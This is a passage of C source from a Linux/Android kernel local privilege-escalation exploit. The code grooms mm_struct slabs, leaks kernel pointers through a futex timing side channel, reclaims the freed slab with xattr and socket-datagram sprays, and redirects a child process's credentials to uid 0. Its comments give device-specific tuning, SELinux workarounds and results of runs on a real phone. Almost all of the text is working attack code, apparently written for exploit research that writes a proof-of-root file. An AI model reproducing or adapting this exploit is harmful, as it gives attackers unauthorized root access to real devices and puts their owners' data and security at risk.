        /* On the device SELinux denies mount(2) for the shell domain, so fall
         * back to putting the xattr store on whatever filesystem XATTR_MOUNT
         * already lives on.  The spray only needs *some* file that accepts a
         * 32 KiB xattr value; measured on the device: without this the spray
         * never armed at all ("[reclaim] spray armed=0"). */
        printf("[reclaim] tmpfs mount failed (errno=%d); using %s as-is\n",
               errno, XATTR_MOUNT);
        fflush(stdout);
    }
    return 0;
}

/* Create every file up front, so that the post-discard window contains only
 * setxattr() calls.
 *
 * open(O_CREAT) allocates kernel objects (dentry, inode, file), and one of those
 * allocations can take the freshly discarded 32 KiB block before our payload
 * does -- which is exactly the failure mode observed earlier, where the page
 * came back as somebody else's mm_struct.  Creating the files before the
 * discard removes that competition from the critical window.
 */
#ifdef GL_MEMFD_XATTR
static int memfd_prepare(void);
#endif

static int xattr_spray_arm(void)
{
#ifdef GL_MEMFD_XATTR
    return memfd_prepare();
#endif
    for (int i = 0; i < XATTR_MAX_CALLS; i++) {
        snprintf(g_xattr_path[i], sizeof g_xattr_path[i], XATTR_MOUNT "/f%d", i);
        int fd = open(g_xattr_path[i], O_CREAT | O_RDWR, 0600);
        if (fd < 0)
            return -1;
        close(fd);
    }
    return 0;
}

/* Post-discard: only setxattr, nothing else. */
#ifdef GL_MEMFD_XATTR
/* The device denies mount(2) to the shell domain, but a memfd *is* tmpfs, so
 * fsetxattr() on one gives the same 32 KiB shmem xattr allocation without
 * mounting anything -- and fgetxattr() can read the value back, which is the
 * only way to tell whether the reclaimed page really carries our payload.
 * The device runs the whole exploit as uid 2000, so the namespace has to be
 * "user." (security.* needs CAP_SYS_ADMIN). */
static int g_memfd = -1;

static int memfd_prepare(void)
{
    if (g_memfd >= 0)
        return 0;
    errno = 0;
    g_memfd = (int)syscall(SYS_memfd_create, "glx", 0);
    printf("[reclaim] memfd_create -> %d errno=%d\n", g_memfd, errno);
    fflush(stdout);
    return g_memfd >= 0 ? 0 : -1;
}
#endif

static int xattr_spray(const unsigned char *payload, int calls)
{
    char name[32];
    int made = 0;
    for (int i = 0; i < calls && i < XATTR_MAX_CALLS; i++) {
#ifdef GL_MEMFD_XATTR
        snprintf(name, sizeof name, "user.k%d", i);
        errno = 0;
        if (fsetxattr(g_memfd, name, payload, XATTR_PAYLOAD, 0) < 0) {
            if (i == 0)
                printf("[reclaim] fsetxattr(%s, %d bytes) -> errno=%d\n",
                       name, XATTR_PAYLOAD, errno);
            break;
        }
#else
        snprintf(name, sizeof name, "security.k%d", i);
        if (setxattr(g_xattr_path[i], name, payload, XATTR_PAYLOAD, 0) < 0)
            break;
#endif
        made++;
    }
    g_xattr_made = made;
    return made;
}

static int send_burst(const unsigned char *payload)
{
    unsigned socket_index = burst_index++ % SPRAY_SOCKS;
    int *pair = spray_sockets[1][socket_index];
    return send(pair[0], payload, SPRAY_BYTES, MSG_DONTWAIT) == SPRAY_BYTES ? 0 : -1;
}

static int prefill_dma_cache(const unsigned char *payload)
{
#ifdef GL_SPRAY_ORDER3
    /* The prefill exists to warm dma-kmalloc-4k for the order-0 second spray.
     * With 32 KiB datagrams the allocations land in the page allocator instead,
     * so watching that cache can only time out -- measured on
     * gl-unixspray-r1, where the exploit gave up right after "before free". */
    (void)payload;
    return 0;
#endif
#ifdef GL_FIXED_GEOM
    /* No counters to watch: send the same upper bound the observing loop
     * already used.  The point of the prefill is to have dma-kmalloc-4k pages
     * ready for the second spray, not to hit an exact slab count. */
    for (int sends = 0; sends < 400; sends++)
        if (send_prefill(payload) < 0)
            return -1;
    return 400;
#else
    long initial_slabs = cache_slabs("dma-kmalloc-4k");
    if (initial_slabs < 0)
        return -1;

    for (int sends = 0; sends < 400; sends++) {
        if (send_prefill(payload) < 0)
            return -1;
        long current_slabs = cache_slabs("dma-kmalloc-4k");
        if (current_slabs < 0)
            return -1;
        if (current_slabs > initial_slabs) {
            for (int i = 0; i < 7; i++)
                if (send_prefill(payload) < 0)
                    return -1;
            return sends + 8;
        }
    }
    errno = ETIMEDOUT;
    return -1;
#endif
}

/* Pin every thread of `pid` to `cpu`.
 *
 * sched_setaffinity(pid) only affects the thread group leader, and the leaker
 * is a process with KS_THREADS pile threads.  Those threads migrate across all
 * vCPUs, and every CPU that runs a kernel thread while this mm is current picks
 * up an active_mm borrow, i.e. an extra mm_count reference.  free_mm() (and
 * with it the first free of the target slab, i.e. its freeze) runs on whichever
 * CPU performs the LAST mmdrop, so a single stray borrow moves the freeze off
 * the groom cpu and the drain there can never see the slab.
 *
 * Pinning every tid keeps the whole process -- including the final exit -- on
 * the groom cpu. */
static int pin_threads(pid_t pid, int cpu)
{
    char dir[64];
    DIR *d;
    struct dirent *de;
    int pinned = 0;

    snprintf(dir, sizeof(dir), "/proc/%d/task", (int)pid);
    d = opendir(dir);
    if (!d)
        return -1;
    while ((de = readdir(d)) != NULL) {
        char *end;
        long tid = strtol(de->d_name, &end, 10);
        if (!*de->d_name || *end)
            continue;
        cpu_set_t set;
        CPU_ZERO(&set);
        CPU_SET(cpu % CPU_SETSIZE, &set);
        if (sched_setaffinity((pid_t)tid, sizeof(set), &set) == 0)
            pinned++;
    }
    closedir(d);
    return pinned;
}

/* Runs in the live child once its creds have been redirected.  Its euid is 0
 * at that point, so the file is created with root ownership by an ordinary
 * unprivileged process. */
static void gl_proof_signal(int sig)
{
	static const char *paths[] = {
		"/tmp/proof-uid0.txt", "/proof-uid0.txt", "/data/local/tmp/proof-uid0.txt"
	};
	char buf[256];
	int n = snprintf(buf, sizeof(buf),
			 "MARK_UID0 uid=%d euid=%d pid=%d\n",
			 (int)getuid(), (int)geteuid(), (int)getpid());
	int first_ok = -1;
	(void)sig;
	/* Always announce on the console first: that alone proves uid 0 code
	 * execution even if no filesystem path is writable. */
	(void)!write(1, buf, (size_t)n);
	for (unsigned i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
		char t[160];
		int tt;
		errno = 0;
		int fd = open(paths[i], O_WRONLY | O_CREAT | O_TRUNC, 0644);
		tt = snprintf(t, sizeof(t), "[proof] open %s -> %d errno=%d\n",
			      paths[i], fd, errno);
		(void)!write(1, t, (size_t)tt);
		if (fd >= 0) {
			ssize_t w = write(fd, buf, (size_t)n);
			close(fd);
			(void)w;
			if (first_ok < 0)
				first_ok = (int)i;
			break;
		}
	}
	{
		char line[128];
		int m = snprintf(line, sizeof(line), "[proof] wrote path#%d (uid=%d)\n",
				 first_ok, (int)getuid());
		(void)!write(1, line, (size_t)m);
	}
	_exit(first_ok >= 0 ? 0 : 1);
}

static int start_ksnitch_child(struct shared_result *shared,
                               const char *range_start, const char *range_end,
                               struct proc_ref *process)
{
    pid_t pid = fork();
    if (pid < 0)
        return -1;
    if (pid == 0) {
        prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
        child_close_inherited_fds();
        /* The groom pins every child to one cpu (SLUB's frozen list is per-cpu,
         * so a slab frozen on cpu A is invisible to the drain on cpu B).  The
         * leaker is the one exception: KernelSnitch's pile needs the whole
         * machine, and cramming 1024 threads onto one vCPU was measured to
         * collapse the channel.  Undo the pin here only. */
        {
            cpu_set_t all;
            long n = sysconf(_SC_NPROCESSORS_ONLN);
            CPU_ZERO(&all);
            for (long i = 0; i < n && i < CPU_SETSIZE; i++)
                CPU_SET((int)i, &all);
            if (n > 0)
                sched_setaffinity(0, sizeof(all), &all);
        }
        while (!__atomic_load_n(&shared->go, __ATOMIC_ACQUIRE))
            sched_yield();
        char *arguments[] = {"ksnitch", (char *)range_start,
                             (char *)range_end, NULL};
        ksnitch_set_shared_result(&shared->mm, &shared->state);
        int status = ksnitch_main(3, arguments);
        if (!__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE))
            __atomic_store_n(&shared->state, status == 0 ? -2 : -3,
                             __ATOMIC_RELEASE);

        /* Do NOT exit here when the leak succeeded.
         *
         * The whole point of the leak is that the leaker's mm_struct stays
         * allocated: the reclaim needs that exact object's slab to survive
         * until it can be discarded at a chosen moment.  Calling _exit() right
         * after the leak destroys the mm immediately, so every later step works
         * on a dangling pointer -- which is exactly what the kpageflags
         * measurements showed ("BASELINE ... flags=0x400 slab=no": the target
         * page was already a buddy page while the leaker was supposedly still
         * holding it, and its whole PFN neighbourhood was non-slab as well).
         *
         * So on success the child parks itself and keeps its mm alive.  The
         * parent kills it at the moment it wants the slab released, which is
         * the intended discard trigger. */
        if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 1) {
            /* Park, but keep polling: once the parent has redirected this
             * process's creds it raises state to 2, and this process then
             * writes the proof file as uid 0.
             *
             * A signal cannot be used for that: after the redirect this
             * process's real uid is 0, so the uid-2000 parent gets EPERM from
             * kill() -- measured on gl-cred-r26, which escalated correctly but
             * could not wake the child ("proof file not found errno=2"). */
            for (;;) {
                if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 2)
                    gl_proof_signal(0);
                usleep(2000);
            }
        }
        _exit(status);
    }

    process->pid = pid;
#ifdef GL_NO_SHRINK
    /* Do not open /proc/<leaker>/mem here.
     *
     * That fd is inherited by every process forked afterwards (the 994 wave
     * children), so the leaker's mm_count never reaches zero and its mm_struct
     * object is never freed -- the target slab then keeps one live object and
     * can never be emptied (gl-ns-r19: the free of the other 32 objects went
     * into the target page, objects_partial 488 -> 456, but slabs did not
     * move).  The drain path releases the slab by killing the task, so the fd
     * is not needed at all. */
    process->mem_fd = -1;
#else
    process->mem_fd = open_mem(pid);
    if (process->mem_fd < 0) {
        int saved_errno = errno;
        kill(pid, SIGKILL);
        waitpid(pid, NULL, 0);
        process->pid = -1;
        errno = saved_errno;
        return -1;
    }
#endif
    __atomic_store_n(&shared->go, 1, __ATOMIC_RELEASE);
    return 0;
}

__attribute__((noinline))
static void wait_for_gdb_mm(struct shared_result *shared)
{
    printf("[gdb] waiting for host to set target mm; target_pid=%d shared=%p\n",
           g_target_pid, (void *)shared);
    uint64_t start = probe_now_ms();
    while (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 0 &&
           probe_now_ms() - start < 180000)
        usleep(10000);
}

static void close_all_sockets(void)
{
    for (unsigned kind = 0; kind < 2; kind++)
        for (unsigned i = 0; i < SPRAY_SOCKS; i++) {
            close(spray_sockets[kind][i][0]);
            close(spray_sockets[kind][i][1]);
        }
}

/* Read the first 8 bytes of the address /proc/sys/kernel/random/boot_id now
 * points at.  proc_do_uuid() formats the 16 bytes it reads as
 * xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx, in memory order, so the first 8 bytes
 * are the first 16 hex digits.  With &random_table[5].data pointed at
 * mm + 0x318 this yields mm->owner, i.e. our task_struct, without any read
 * primitive other than this file. */
static uint64_t g_gl_init_cred;
/* Live child used as the credential target.  The mm the groom reclaims belongs
 * to the leaker it has to kill, so that mm's owner is a dead task; this child
 * is leaked separately and stays parked. */
static uint64_t g_gl_mm_b;
static long g_zone0;
/* Ballast children, kept so the fixed-geometry path can use them as the
 * prefill/drain vehicle after the target page is frozen. */
static struct proc_ref *g_ballast;
static size_t g_ballast_n;
/* Padding children (fixed-geometry path).  They are ours, so they must be part
 * of the tight-empty release: if one landed in the target slab it pins that
 * slab forever (measured: exactly 4 objects left over in gl-dsym-r13). */
static struct proc_ref *g_pad;
static size_t g_pad_n;
/* Burn phase (fixed-geometry path): children forked before the live child so
 * the mm cache's node partial list -- which holds pages with OTHER processes'
 * mm_structs -- is consumed.  A page taken from that list can never be emptied
 * (the foreign objects stay), so the target slab has to come from a fresh slab
 * handed out by the buddy allocator. */
static struct proc_ref *g_burn;
static size_t g_burn_n;
/* Slot of the leaked object inside its order-3 slab, from the leak itself.
 * Without slab counters this is the only way to know which of our children
 * share the target slab. */
static long g_gl_slot = -1;
static int g_gl_pid_b = -1;
static struct shared_result *g_gl_sh2;

static int bootid_first_qword(uint64_t *out)
{
	char buf[64];
	unsigned char v[16];
	int fd, k = 0, hi = -1;
	ssize_t n;

	fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	buf[n] = '\0';
	for (int i = 0; buf[i] && k < 16; i++) {
		int c = buf[i], d;
		if (c >= '0' && c <= '9')
			d = c - '0';
		else if (c >= 'a' && c <= 'f')
			d = c - 'a' + 10;
		else if (c >= 'A' && c <= 'F')
			d = c - 'A' + 10;
		else
			continue;
		if (hi < 0) {
			hi = d;
		} else {
			v[k++] = (unsigned char)((hi << 4) | d);
			hi = -1;
		}
	}
	if (k < 8)
		return -1;
	*out = 0;
	for (int i = 0; i < 8; i++)
		*out |= (uint64_t)v[i] << (8 * i);
	return 0;
}

#ifdef GL_CAPTURE_OWNER
/* Read the sprayed datagrams back and look for a task pointer the kernel wrote
 * into our fake lock's ->owner during the walk.
 *
 * try_to_take_rt_mutex() does rt_mutex_set_owner(lock, task) while the chain is
 * walking, so the fake lock's owner field ends up holding a real task_struct
 * pointer.  With AF_UNIX datagrams that page is still owned by the socket, so
 * recv(MSG_PEEK) hands it back -- exactly the "capture owner" step the HLK
 * reference uses, and the only way to learn a real task pointer without any
 * kernel symbol.
 */
/* Diff every peeked datagram against the payload we sent: the socket that
 * holds the page the kernel touched is the one with differences, and the
 * differing offsets are exactly the fields the walk wrote. */
static void capture_diff(const unsigned char *sent, size_t len)
{
	static unsigned char buf[SPRAY_BYTES + 64];
	int best = -1, best_n = 0;

	for (unsigned i = 0; i < SPRAY_SOCKS; i++) {
		int fd = spray_sockets[1][i][1];
		ssize_t n = recv(fd, buf, SPRAY_BYTES, MSG_PEEK | MSG_DONTWAIT);
		if (n < (ssize_t)len)
			continue;
		int nd = 0;
		for (size_t k = 0; k + 7 < len; k += 8)
			if (memcmp(buf + k, sent + k, 8))
				nd++;
		if (len >= 0x1558 && memcmp(buf + 0x1550, sent + 0x1550, 8))
			printf("[capture] sock %d FT.sched_class=%#llx sent=%#llx\n",
			       (int)i, *(unsigned long long *)(buf + 0x1550),
			       *(unsigned long long *)(sent + 0x1550));
		if (nd > best_n) {
			best_n = nd;
			best = (int)i;
		}
	}
	printf("[capture] best socket=%d changed=%d\n", best, best_n);
	if (best < 0 || !best_n)
		return;
	int fd = spray_sockets[1][best][1];
	ssize_t n = recv(fd, buf, SPRAY_BYTES, MSG_PEEK | MSG_DONTWAIT);
	if (n < (ssize_t)len)
		return;
	for (size_t k = 0; k + 7 < len; k += 8) {
		uint64_t a, b;
		if (!memcmp(buf + k, sent + k, 8))
			continue;
		memcpy(&a, sent + k, 8);
		memcpy(&b, buf + k, 8);
		printf("[capture]   +%#04zx: %#llx -> %#llx\n", k,
		       (unsigned long long)a, (unsigned long long)b);
	}
	fflush(stdout);
}

/* xattr variant of capture_diff: read every stored xattr value back and diff
 * it against what we wrote.  The setxattr path hits on every QEMU run, so the
 * oracle logic can be developed here and only the spray medium differs from
 * the device build. */
#ifdef GL_CAPTURE_XATTR
static void capture_xattr_diff(const unsigned char *sent, size_t len)
{
	static unsigned char buf[XATTR_PAYLOAD];
	char nm[32];
	int best = -1, best_n = 0;

	for (int i = 0; i < XATTR_MAX_CALLS; i++) {
		ssize_t rn;
		snprintf(nm, sizeof nm, "security.k%d", i);
		rn = getxattr(g_xattr_path[i], nm, buf, sizeof buf);
		if (rn != (ssize_t)len)
			continue;
		int nd = 0;
		for (size_t k = 0; k + 7 < len; k += 8)
			if (memcmp(buf + k, sent + k, 8))
				nd++;
		if (nd > best_n) {
			best_n = nd;
			best = i;
		}
	}
	printf("[capture] xattr best index=%d changed=%d\n", best, best_n);
	if (best < 0 || !best_n)
		return;
	for (size_t k = 0; k + 7 < len; k += 8) {
		uint64_t a, b;
		snprintf(nm, sizeof nm, "security.k%d", best);
		if (getxattr(g_xattr_path[best], nm, buf, sizeof buf) != (ssize_t)len)
			break;
		if (!memcmp(buf + k, sent + k, 8))
			continue;
		memcpy(&a, sent + k, 8);
		memcpy(&b, buf + k, 8);
		printf("[capture]   +%#04zx: %#llx -> %#llx\n", k,
		       (unsigned long long)a, (unsigned long long)b);
	}
	fflush(stdout);
}
#endif

static int capture_owner(uint64_t *out)
{
	static unsigned char buf[SPRAY_BYTES + 64];
	int found = 0;

	for (unsigned i = 0; i < SPRAY_SOCKS; i++) {
		int fd = spray_sockets[1][i][1];
		for (int k = 0; k < SPRAY_PER_SOCKET * 8; k++) {
			ssize_t n = recv(fd, buf, SPRAY_BYTES, MSG_PEEK | MSG_DONTWAIT);
			if (n < 0x60)
				break;
			uint64_t v;
			memcpy(&v, buf + 0x58, 8);   /* lock->owner with GL_HDR=0 */
			if (v >= 0xffff000000000000ull) {
				printf("[capture] socket=%u owner=%#llx\n", i,
				       (unsigned long long)v);
				if (!found++) {
					*out = v;
					return 0;
				}
			}
			break;
		}
	}
	printf("[capture] %d owner-like value(s)\n", found);
	return found ? 0 : -1;
}
#endif

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    /* core_pattern is "|/tmp/h h", so the kernel starts us with argv[1]=="h".
     * At that point we are uid 0. */
    if (argc > 1 && strcmp(argv[1], "h") == 0)
        return gl_helper_main("/tmp/rooted");
    int gdb_mode = argc >= 4 && strcmp(argv[3], "gdb") == 0;
    g_offline_diag = argc >= 4 && strcmp(argv[3], "offline") == 0;
    if (argc < 3) {
        fprintf(stderr, "usage: %s KERNEL_VA_START KERNEL_VA_END [gdb|offline]\n",
                argv[0]);
        return 2;
    }

    /* Do NOT pin this process, and in particular do not pin the KernelSnitch
     * child that inherits our affinity mask.
     *
     * Pinning to one CPU looked harmless (it presumably stabilises timing), but
     * the child inherits it: all 1024 pile threads then share a single vCPU, so
     * the congested futex bucket never builds a long waiter queue.  That is
     * exactly why the same 1024-thread build measured a pile of 50-54us (23-26x,
     * usually failing) when run from this probe, versus 77-93us (35-45x, leaking
     * on 4 of 4 runs) when run standalone -- mm_reclaim_probe was silently
     * crippling its own side channel.
     *
     * Nothing here needs pinning: the reclaim phase is driven by slab counters,
     * not by timing.
     */

    struct rlimit file_limit;
    if (getrlimit(RLIMIT_NOFILE, &file_limit) == 0) {
        file_limit.rlim_cur = file_limit.rlim_max;
        setrlimit(RLIMIT_NOFILE, &file_limit);
    }

    struct cache_info mm_cache;
    struct cache_info dma_cache;
    if (cache_info("mm_struct", &mm_cache) < 0 ||
        cache_info("dma-kmalloc-4k", &dma_cache) < 0) {
        perror("read slab cache geometry");
        return 1;
    }
    uint64_t slab_bytes = (uint64_t)mm_cache.pages_per_slab * PAGE_SIZE_BYTES;
    if (!mm_cache.objects_per_slab || !slab_bytes ||
        dma_cache.object_size != 4096 || dma_cache.objects_per_slab != 8 ||
        dma_cache.pages_per_slab != 8) {
        fprintf(stderr, "unsupported slab geometry mm=%ld/%ld pages=%ld dma=%ld/%ld pages=%ld\n",
                mm_cache.object_size, mm_cache.objects_per_slab,
                mm_cache.pages_per_slab, dma_cache.object_size,
                dma_cache.objects_per_slab, dma_cache.pages_per_slab);
        return 1;
    }
    printf("[probe] uid=%d mm_struct size=%ld objs/slab=%ld slab_bytes=%llu slabs=%ld\n",
           getuid(), mm_cache.object_size, mm_cache.objects_per_slab,
           (unsigned long long)slab_bytes, mm_cache.slabs);
    printf("[probe] dma-kmalloc-4k size=%ld objs/slab=%ld pages/slab=%ld slabs=%ld\n",
           dma_cache.object_size, dma_cache.objects_per_slab,
           dma_cache.pages_per_slab, dma_cache.slabs);

    for (unsigned kind = 0; kind < 2; kind++)
        for (unsigned i = 0; i < SPRAY_SOCKS; i++)
            spray_sockets[kind][i][0] = spray_sockets[kind][i][1] = -1;

    struct proc_ref *held = calloc(MAX_HELD_PROCESSES, sizeof(*held));
    if (!held) {
        perror("calloc held processes");
        return 1;
    }
    for (size_t i = 0; i < MAX_HELD_PROCESSES; i++)
        held[i].mem_fd = -1;

#ifdef GL_FIXED_GEOM
    /* Burn the node partial list before anything the groom depends on.  Each
     * child takes one mm_struct; once the partial pages are used up the
     * allocator asks the buddy allocator for fresh slabs, and from then on the
     * fill is contiguous and entirely ours. */
    {
        struct proc_ref *burn = calloc(GL_BURN, sizeof(*burn));
        g_burn = burn;
        if (burn) {
            size_t made = 0;
            for (size_t i = 0; i < GL_BURN; i++) {
                burn[i].mem_fd = -1;
                if (start_sleeper_nofd(&burn[i]) < 0)
                    break;
                made++;
            }
            g_burn_n = made;
            printf("[groom] burn: %zu mm(s) to consume the partial list\n", made);
            fflush(stdout);
        }
    }
#endif

    struct proc_ref boundary = {.pid = -1, .mem_fd = -1};
    /* Declared here, not where it is first assigned, because fail_with_leak:
     * below is reachable from labels that appear before the assignment and
     * the cleanup path closes leak.mem_fd. */
    struct proc_ref leak = {.pid = -1, .mem_fd = -1};
    /* Pin the whole groom to one cpu.
     *
     * SLUB's frozen/partial list is PER CPU.  A slab becomes frozen on whichever
     * cpu frees its first object, and only a drain on that same cpu can
     * unfreeze (and therefore discard) it.  Measured consequence of not doing
     * this: mm_users and mm_count both read 0 for the leaked mm, 38 slabs went
     * to 14, and page S was still not ours -- the target slab had been frozen
     * on some other cpu's list and cpu 2's drain never saw it.
     *
     * copy_mm() runs in the forking task, so pinning here also makes every
     * mm_struct allocation happen on this cpu.  Only the leaker child widens
     * its own affinity again (see start_ksnitch_child). */
    {
        cpu_set_t one;
        CPU_ZERO(&one);
        CPU_SET(2, &one);
        if (sched_setaffinity(0, sizeof(one), &one) < 0)
            perror("sched_setaffinity (groom cpu)");
        else
            printf("[groom] groom cpu = 2 (inherited by every child)\n");
        fflush(stdout);
    }
    g_pin_child_cpu = 2;

    size_t held_count = 0;

#ifdef GL_CHAIN_CRED
    /* Leak a LIVE child's mm first, before any of the groom's own allocations,
     * so its mm_struct cannot land in the slab the groom will discard.  This
     * is the task whose creds the last stage will redirect. */
    g_gl_mm_b = 0;
    g_gl_pid_b = -1;
    {
        /* MUST be shared, like `shared` below: the child polls shared->go and
         * publishes shared->state, so a private (calloc) copy makes the child
         * wait forever on a flag the parent only ever sets in its own copy. */
        struct shared_result *sh2 = mmap(NULL, PAGE_SIZE_BYTES,
            PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (sh2 == MAP_FAILED)
            sh2 = NULL;
        else
            memset(sh2, 0, sizeof(*sh2));
        g_gl_sh2 = sh2;
        struct proc_ref l2 = { -1, -1 };
        int rc2 = sh2 ? start_ksnitch_child(sh2, argv[1], argv[2], &l2) : -1;
        printf("[gl] live child: start rc=%d pid=%d errno=%d\n", rc2,
               (int)l2.pid, errno);
        fflush(stdout);
        if (rc2 == 0) {
            uint64_t t0 = probe_now_ms();
            while (__atomic_load_n(&sh2->state, __ATOMIC_ACQUIRE) == 0 &&
                   probe_now_ms() - t0 < 300000)
                usleep(10000);
            if (__atomic_load_n(&sh2->state, __ATOMIC_ACQUIRE) == 1 && sh2->mm) {
                g_gl_mm_b = sh2->mm;
                g_gl_pid_b = (int)l2.pid;
                printf("[gl] live child mm=%#llx pid=%d\n",
                       (unsigned long long)g_gl_mm_b, g_gl_pid_b);
            } else {
                printf("[gl] live child leak failed state=%d\n",
                       __atomic_load_n(&sh2->state, __ATOMIC_ACQUIRE));
            }
            fflush(stdout);
        }
    }
#endif

    size_t objects_per_slab = (size_t)mm_cache.objects_per_slab;

    /* Locate the objects of one freshly opened slab, without assuming that the
     * fork which observed the slab count go up is the slab's FIRST object.
     *
     * SLUB batches up to cpu_partial objects per CPU before it touches the node
     * lists, so the slab count can rise while the new slab already holds
     * several objects.  Measured: the boundary fork saw 0 previous objects on
     * one boot and 33 on another (work/logs/reclaim-r28g.log vs
     * reclaim-r28l.log).  Assuming "boundary == object 0" then puts the leaker
     * in the wrong slab on the second kind of boot and the target slab can
     * never be emptied -- exactly the 20 -> 20 -> 20 signature.
     *
     * So: keep forking until the slab count goes up (fresh slab opened), then
     * keep forking until it goes up AGAIN -- everything in between is exactly
     * one slab, and its object count is measured rather than assumed. */
#ifndef GL_FIXED_GEOM
    long previous_slabs = mm_cache.slabs;
    int opened = 0;
    size_t slab_objects = 0;
    for (size_t i = 0; i < MAX_HELD_PROCESSES; i++) {
        struct proc_ref candidate = {.pid = -1, .mem_fd = -1};
        if (start_sleeper(&candidate) < 0) {
            perror("find mm_struct slab boundary");
            goto fail_before_leak;
        }
        long current_slabs = cache_slabs("mm_struct");
        if (current_slabs < 0) {
            perror("read mm_struct slab count");
            kill(candidate.pid, SIGKILL);
            waitpid(candidate.pid, NULL, 0);
            close(candidate.mem_fd);
            goto fail_before_leak;
        }
        if (current_slabs > previous_slabs) {
            if (opened) {
                /* The slab we were filling just closed.
                 *
                 * `boundary` stays as it was -- it IS the first object of that
                 * slab and is what we will keep holding while everything else
                 * in the slab is released.  `candidate` starts the next slab and
                 * is released immediately so it cannot pin the slab we just
                 * finished. */
                kill(candidate.pid, SIGKILL);
                waitpid(candidate.pid, NULL, 0);
                close(candidate.mem_fd);
                break;
            }
            opened = 1;
            slab_objects = 0;
            boundary = candidate;       /* first object of the fresh slab */
            previous_slabs = current_slabs;
            continue;
        }
        if (opened)
            slab_objects++;
        else
            held[held_count++] = candidate;
        previous_slabs = current_slabs;
    }
    if (!opened || slab_objects == 0) {
        fprintf(stderr, "mm_struct slab boundary not found\n");
        goto fail_before_leak;
    }
    printf("[groom] boundary pid=%d previous_processes=%zu mm_slabs=%ld "
           "objects_in_slab=%zu (cache says %zu)\n",
           boundary.pid, held_count, cache_slabs("mm_struct"),
           slab_objects + 1, objects_per_slab);

    /* The boundary scan watches cache_slabs() for a rollover, but that counter
     * also moves when other processes allocate, and when SLUB discards a slab,
     * so a spurious rollover makes the measured slab look far smaller than it
     * is.  Measured 6 against a nominal 36 (work/logs/noshrink2-r2.log); with
     * objects_per_slab = 6 the leaker no longer lands on the LAST object of the
     * target slab, so freeing it can never empty that slab -- which is exactly
     * the "mm slabs N -> N -> N" failure this whole groom exists to avoid.
     *
     * So only accept the measurement when it is plausible: per-CPU batching can
     * legitimately hide a few objects at either end, but not a whole order of
     * magnitude. */
    if (slab_objects + 1 < objects_per_slab) {
        if ((slab_objects + 1) * 2 >= objects_per_slab) {
            objects_per_slab = slab_objects + 1;
        } else {
            printf("[groom] boundary scan saw %zu objects but the cache says "
                   "%zu; treating the rollover as spurious and keeping %zu\n",
                   slab_objects + 1, objects_per_slab, objects_per_slab);
            fflush(stdout);
        }
    }

#else
    /* No counters, so no rollover to watch.  The run's first object is the
     * "boundary" -- it is not needed for the discard: the tight-empty step
     * releases `post` as well, so the target slab reaches inuse == 0 while it
     * sits on the node partial list and discard_slab() runs from
     * __slab_free() without any freeze of that particular page. */
    objects_per_slab = GL_FIXED_OBJS;
    printf("[groom] fixed geometry: %zu objects/slab (896-byte, order-3), "
           "boundary scan skipped\n", objects_per_slab);
    fflush(stdout);

    /* Close out the slab the LIVE CHILD's mm sits in.
     *
     * That child (leaked early for the credential target, and deliberately kept
     * alive) is allocated first, and without the counter-based boundary scan
     * nothing moves the fill away from its slab: the next objects_per_slab
     * allocations -- exactly our pre[] run -- fill that same slab, so the
     * leaker ends up sharing it with a task that never exits.  Such a slab can
     * never be emptied, so the discard never happens, the spray never reclaims
     * it, and the walk then runs on a fake lock that is not ours (which is what
     * crashed the phone: mm_b=0xffffffdcc60e5780 sits inside S=0xffffffdcc60e0000).
     *
     * Forking one full slab of padding here makes the child's slab full, so the
     * fill that follows starts in a fresh one. */
    {
        /* The leak tells us exactly where the live child sits, so the padding
         * can be sized to close ITS slab instead of blindly forking a whole
         * one: a blind pad leaves the fill starting mid-slab, the target slab
         * then keeps a few foreign objects, and it can never be emptied --
         * measured on gl-dsym-r12, where only 32 of the 36 objects went away. */
        long slot_b = -1;
        if (g_gl_mm_b)
            /* (mm & 0x7FFF) / 896: the low bits of the address inside its
             * 32 KiB slab give the object index.  The earlier mask here was
             * 31*1024 = 0x7C00, which cleared the low ten bits and therefore
             * returned a rounded-down index -- the padding was then sized from
             * a wrong slot. */
            slot_b = (long)((g_gl_mm_b & 0x7FFFu) / 896);
        size_t want = objects_per_slab;
        if (slot_b >= 0 && (size_t)slot_b < objects_per_slab)
            want = objects_per_slab - 1 - (size_t)slot_b;
        struct proc_ref *pad = calloc(objects_per_slab + 1, sizeof(*pad));
        g_pad = pad;
        size_t made = 0;
        if (pad) {
            for (size_t i = 0; i < want; i++) {
                pad[i].mem_fd = -1;
                if (start_sleeper_nofd(&pad[i]) < 0)
                    break;
                made++;
            }
            g_pad_n = made;
            printf("[groom] pad: %zu child(ren), live child slot=%ld, to close "
                   "its slab (mm=%#llx)\n", made, slot_b,
                   (unsigned long long)g_gl_mm_b);
            fflush(stdout);
        }
    }
#endif

    /* Fill the target slab completely, leaving exactly one slot for the leaker.
     *
     * Layout inside slab S (measured, not assumed -- see the loop above):
     *     boundary       = object 0
     *     pre[0..n-2]    = objects 1..n-1   (n = objects_per_slab)
     *     leaker         = object n-1, the last one
     *
     * so pre_count is objects_per_slab - 2: one slot is the boundary we already
     * hold, one is reserved for the leaker which is forked next.  Getting this
     * wrong is silent -- the leaker simply lands in the following slab and
     * freeing it can never empty the target, which shows up as
     * "mm slabs 21 -> 21 -> 21". */
    size_t pre_count = objects_per_slab - 2;
    struct proc_ref *pre = calloc(pre_count, sizeof(*pre));
    struct proc_ref *post = calloc(objects_per_slab, sizeof(*post));
    struct proc_ref *seeds = calloc(SEED_SLABS * objects_per_slab, sizeof(*seeds));
    struct shared_result *shared = mmap(NULL, PAGE_SIZE_BYTES,
        PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    unsigned char *payload = malloc(SPRAY_BYTES);
    if (!pre || !post || !seeds || shared == MAP_FAILED || !payload) {
        perror("allocate grooming state");
        goto fail_before_leak;
    }
